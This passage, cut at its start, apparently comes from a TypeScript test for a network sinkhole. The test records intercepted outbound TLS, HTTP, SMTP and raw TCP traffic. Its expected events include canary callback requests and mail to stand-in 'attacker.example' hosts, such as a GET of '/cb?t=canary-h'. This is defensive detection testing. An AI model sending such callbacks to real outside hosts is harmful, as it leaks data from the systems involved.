        /^220 kovo-sinkhole ESMTP\r\n250 kovo-sinkhole\r\n250 OK\r\n250 OK\r\n354 [^\n]*\n250 OK\r\n221 Bye\r\n$/,
      )
      await stream(socketPath, preamble(2, 8080), Buffer.from('\x00\x01binary-handshake\r\n'))
      await new Promise<void>(resolve => {
        const s = connect(socketPath, () => s.end(preamble(2, 443)))
        s.on('close', () => resolve())
      })
      await until(
        () => live,
        ws => ws.some(w => w.event.kind === 'tcp_connect_only'),
      )
    })
    const events = witnesses.map(w => w.event)
    assert.deepEqual(events[0], { kind: 'tls_client_hello', sni: 'canary-sni.attacker.example' })
    assert.deepEqual(events[1], {
      kind: 'http_request',
      method: 'GET',
      target: '/cb?t=canary-h',
      host: 'canary-h.attacker.example',
    })
    assert.deepEqual(
      events
        .filter(e => e.kind === 'smtp_command')
        .map(e => (e.kind === 'smtp_command' ? `${e.verb} ${e.argument}` : '')),
      [
        'EHLO app',
        'MAIL FROM:<a@app.test>',
        'RCPT TO:<canary-m@attacker.example>',
        'DATA ',
        'QUIT ',
      ],
    )
    const data = events.find(e => e.kind === 'smtp_data')
    assert.equal(data?.kind === 'smtp_data' ? data.text : null, 'Subject: hi\r\n\r\nbody\r\n')
    const raw = events.find(e => e.kind === 'tcp_payload')
    assert.equal(
      raw?.kind === 'tcp_payload' ? Buffer.from(raw.headBase64, 'base64').toString('latin1') : null,
      '\x00\x01binary-handshake\r\n',
    )
    assert.equal(events.at(-1)?.kind, 'tcp_connect_only')
    assert.ok(strictlyOrdered(witnesses))
  })
})
